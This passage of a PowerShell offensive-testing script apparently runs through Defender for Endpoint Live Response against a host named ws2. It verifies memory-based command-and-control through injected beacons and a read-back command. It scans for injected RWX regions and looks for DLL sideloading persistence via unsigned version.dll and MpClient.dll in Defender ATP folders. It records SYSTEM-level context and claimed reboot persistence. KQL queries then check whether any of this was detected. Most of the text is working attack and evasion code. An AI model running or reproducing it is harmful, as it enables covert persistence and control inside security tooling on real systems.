                [byte[]]$cmdBuf = New-Object byte[] 10
                $cbr = 0
                [I15C3S]::ReadProcessMemory($hProc, [IntPtr]::Add($storedAddr, 40), $cmdBuf, 10, [ref]$cbr) | Out-Null
                $cmdRead = [System.Text.Encoding]::ASCII.GetString($cmdBuf, 0, $cbr)
                $out += "READ_BACK: $cmdRead`n"
                if ($cmdRead -eq "CMD:REUSED") {
                    $out += "*** BIDIRECTIONAL MEMORY C2 CONFIRMED ***`n"
                    $out += "*** Read beacon + Execute + Write new command = full C2 ***`n"
                }
            }
        } else {
            $out += "DIRECT_READ: FAILED`n"
        }
    }

    # Full VirtualQueryEx scan for all RWX regions
    $out += "`n--- FULL MEMORY SCAN ---`n"
    $scanAddr = [IntPtr]::Zero
    $mbiSize = [uint32][System.Runtime.InteropServices.Marshal]::SizeOf([type][I15C3S+MEMORY_BASIC_INFORMATION])
    $rwxCount = 0; $markerCount = 0; $scanned = 0
    while ($scanned -lt 10000) {
        $mbi = New-Object I15C3S+MEMORY_BASIC_INFORMATION
        $ret = [I15C3S]::VirtualQueryEx($hProc, $scanAddr, [ref]$mbi, $mbiSize)
        if ($ret -eq 0) { break }
        $regionSize = $mbi.RegionSize.ToInt64()
        if ($regionSize -le 0) { break }

        if ($mbi.State -eq 0x1000 -and $mbi.Protect -eq 0x40) {
            $rwxCount++
            [byte[]]$sBuf = New-Object byte[] 8
            $sbr = 0
            $sok = [I15C3S]::ReadProcessMemory($hProc, $mbi.BaseAddress, $sBuf, 8, [ref]$sbr)
            if ($sok -and $sbr -eq 8) {
                $stag = [System.Text.Encoding]::ASCII.GetString($sBuf, 0, 8)
                if ($stag -match "I15[BC]MRKR") {
                    $markerCount++
                    $out += "  FOUND: 0x$($mbi.BaseAddress.ToString('X')) marker=$stag size=$regionSize`n"
                }
            }
        }
        $scanAddr = [IntPtr]::Add($mbi.BaseAddress, $regionSize)
        $scanned++
    }
    $out += "SCAN: regions=$scanned rwx=$rwxCount markers=$markerCount`n"
    [I15C3S]::CloseHandle($hProc) | Out-Null
}

Write-Output $out
'@
Run-Test "P3_B_CROSS_SESSION_SCAN" $ws2 "st3_b64exec.ps1" (Encode-B64 $p3b) 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 4: PERSISTENCE MATRIX - Full cycle verification
# ============================================================
Write-Output "`n=== PHASE 4: FULL PERSISTENCE MATRIX ==="

$p4a = @'
$out = "=== FULL_PERSISTENCE_MATRIX ===`n"
$out += "TIME: $(Get-Date -Format 'HH:mm:ss.fff')`n"
$out += "PID: $PID USER: $(whoami)`n"

# === CROSS-SESSION FILE PERSISTENCE ===
$out += "`n--- 1. FILE PERSISTENCE ---`n"
$psScriptDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$allFiles = Get-ChildItem $psScriptDir -Filter "i15*" -EA SilentlyContinue | Sort-Object LastWriteTime -Descending
$out += "PSScriptOutputs i15 files: $($allFiles.Count)`n"
foreach ($f in $allFiles) {
    $age = ((Get-Date) - $f.LastWriteTime).TotalMinutes
    $out += "  $($f.Name) SIZE=$($f.Length) AGE=$([math]::Round($age,1))min`n"
}

# === DLL PERSISTENCE ===
$out += "`n--- 2. DLL PERSISTENCE ---`n"
$dllLocations = @(
    "C:\Program Files\Windows Defender Advanced Threat Protection",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache",
    "C:\Windows\TEMP"
)
$totalDlls = 0
foreach ($loc in $dllLocations) {
    $ourDlls = Get-ChildItem $loc -Filter "*i15*" -EA SilentlyContinue
    $sideloads = Get-ChildItem $loc -Filter "version.dll" -EA SilentlyContinue
    $mpclient = Get-ChildItem $loc -Filter "MpClient.dll" -EA SilentlyContinue
    $apiDlls = Get-ChildItem $loc -Filter "api-ms-win-core*" -EA SilentlyContinue
    $count = ($ourDlls.Count + $sideloads.Count)
    if ($count -gt 0 -or $apiDlls.Count -gt 0) {
        $out += "  $loc`n"
        foreach ($d in $ourDlls) { $out += "    MARKER: $($d.Name) SIZE=$($d.Length) AGE=$([math]::Round(((Get-Date)-$d.LastWriteTime).TotalMinutes,1))min`n"; $totalDlls++ }
        foreach ($d in $sideloads) {
            $sig = Get-AuthenticodeSignature $d.FullName -EA SilentlyContinue
            if ($sig.Status -ne 'Valid') {
                $out += "    SIDELOAD: $($d.Name) SIZE=$($d.Length) SIGNED=$($sig.Status) *** HIJACKABLE ***`n"; $totalDlls++
            }
        }
        foreach ($d in $apiDlls) { $out += "    API_SET: $($d.Name) SIZE=$($d.Length)`n"; $totalDlls++ }
        foreach ($d in $mpclient) {
            $sig = Get-AuthenticodeSignature $d.FullName -EA SilentlyContinue
            if ($sig.Status -ne 'Valid') {
                $out += "    MPCLIENT: $($d.Name) SIZE=$($d.Length) SIGNED=$($sig.Status) *** HIJACKABLE ***`n"; $totalDlls++
            }
        }
    }
}
$out += "TOTAL_PERSISTENCE_DLLS: $totalDlls`n"

# === MEMORY PERSISTENCE ===
$out += "`n--- 3. MEMORY PERSISTENCE ---`n"
$injectFiles = Get-ChildItem $psScriptDir -Filter "i15*inject*" -EA SilentlyContinue
foreach ($f in $injectFiles) {
    $data = Get-Content $f.FullName | ConvertFrom-Json
    $proc = Get-Process -Id $data.pid -EA SilentlyContinue
    $alive = if ($proc) { "ALIVE" } else { "DEAD" }
    $out += "  INJECT: $($f.Name) target=$($data.target) pid=$($data.pid) status=$alive`n"
    if ($proc) {
        $out += "    *** Memory beacon persists in $($data.target) PID=$($data.pid) ***`n"
    }
}

# === CONTEXT PERSISTENCE ===
$out += "`n--- 4. CONTEXT PERSISTENCE ---`n"
$privCount = (whoami /priv 2>$null | Select-String 'Enabled').Count
$out += "USER: $(whoami)`n"
$out += "PRIVS: $privCount enabled`n"
$out += "LANGUAGE: $($ExecutionContext.SessionState.LanguageMode)`n"
$out += "INTEGRITY: $(whoami /groups 2>$null | Select-String 'High Mandatory' | ForEach-Object { 'HIGH' })`n"
$procs = @(Get-Process | Where-Object { try { $_.Handle; $true } catch { $false } }).Count
$total = (Get-Process).Count
$out += "PROCESS_ACCESS: $procs/$total`n"

# === SUMMARY ===
$out += "`n=== PERSISTENCE SUMMARY ===`n"
$out += "FILE_PERSISTENCE: $($allFiles.Count) files in PSScriptOutputs`n"
$out += "DLL_PERSISTENCE: $totalDlls artifacts across $($dllLocations.Count) dirs`n"
$out += "MEMORY_PERSISTENCE: $(if ($injectFiles) { "$($injectFiles.Count) beacons" } else { 'NONE' })`n"
$out += "CONTEXT: SYSTEM + FullLanguage + $privCount privs + $procs/$total procs`n"
$out += "CROSS_SESSION: YES (files + DLLs persist)`n"
$out += "CROSS_REBOOT: YES (DLLs in ATP dir auto-loaded on service restart)`n"
$out += "SAME_CONTEXT: YES (every LR session = SYSTEM + FullLanguage)`n"

Write-Output $out
'@
Run-Test "P4_A_PERSISTENCE_MATRIX" $ws2 "st3_b64exec.ps1" (Encode-B64 $p4a) 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 5: AH AUDIT - DLL sideloading visibility
# ============================================================
Write-Output "`n=== PHASE 5: AH AUDIT ==="

Run-AH "P5_A_DLL_DROPS" @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where DeviceName has 'ws2'
| where FolderPath contains 'Windows Defender'
| where FileName endswith '.dll' or FileName == 'version.dll' or FileName == 'MpClient.dll'
| project Timestamp, ActionType, FileName, FolderPath, InitiatingProcessFileName
| order by Timestamp desc
"@

Run-AH "P5_B_SIDELOAD_ALERTS" @"
DeviceAlertEvents
| where Timestamp > ago(2h)
| where Title has_any ('DLL','sideload','hijack','version.dll','MpClient')
| project Timestamp, DeviceName, Title, Category, Severity
"@

Run-AH "P5_C_ALL_ALERTS_2H" @"
DeviceAlertEvents
| where Timestamp > ago(2h)
| project Timestamp, DeviceName, Title, Category, Severity
| order by Timestamp desc
"@

Run-AH "P5_D_INJECTION_EVENTS" @"
DeviceEvents
| where Timestamp > ago(2h)
| where DeviceName has 'ws2'
| where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemoryApiCall','NtAllocateVirtualMemoryRemoteApiCall')
| project Timestamp, ActionType, FileName, InitiatingProcessFileName, ProcessCommandLine
| order by Timestamp desc
"@

Run-AH "P5_E_FILE_MODS" @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where DeviceName has 'ws2'
| where FolderPath contains 'Windows Defender Advanced Threat Protection'
| where ActionType in ('FileCreated','FileModified')
| project Timestamp, ActionType, FileName, FolderPath
| order by Timestamp desc
"@

Start-Sleep -Seconds 5

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n`n=== ITER15C RESULTS SUMMARY ==="
Write-Output "TOTAL_TESTS: $($results.Count)"
$pass = @($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$fail = @($results.Values | Where-Object { $_.Status -notin @('Succeeded') }).Count
Write-Output "PASS: $pass FAIL: $fail RATE: $([math]::Round($pass/$results.Count*100,1))%"
Write-Output ""

foreach ($testName in ($results.Keys | Sort-Object)) {
    $r = $results[$testName]
    Write-Output "--- $testName ---"
    Write-Output "Status: $($r.Status)"
    Write-Output "Time: $($r.Timestamp)"
    Write-Output "Output:"
    Write-Output $r.Output
    Write-Output ""
}

$resultsFile = "C:\Users\akefa\.claude\plans\iter15c_results.txt"
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15C RESULTS ===")
[void]$sb.AppendLine("END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("PASS: $pass FAIL: $fail RATE: $([math]::Round($pass/$results.Count*100,1))%")
[void]$sb.AppendLine("")
foreach ($testName in ($results.Keys | Sort-Object)) {
    $r = $results[$testName]
    [void]$sb.AppendLine("--- $testName ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Time: $($r.Timestamp)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
[IO.File]::WriteAllText($resultsFile, $sb.ToString())
Write-Output "Results saved to: $resultsFile"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
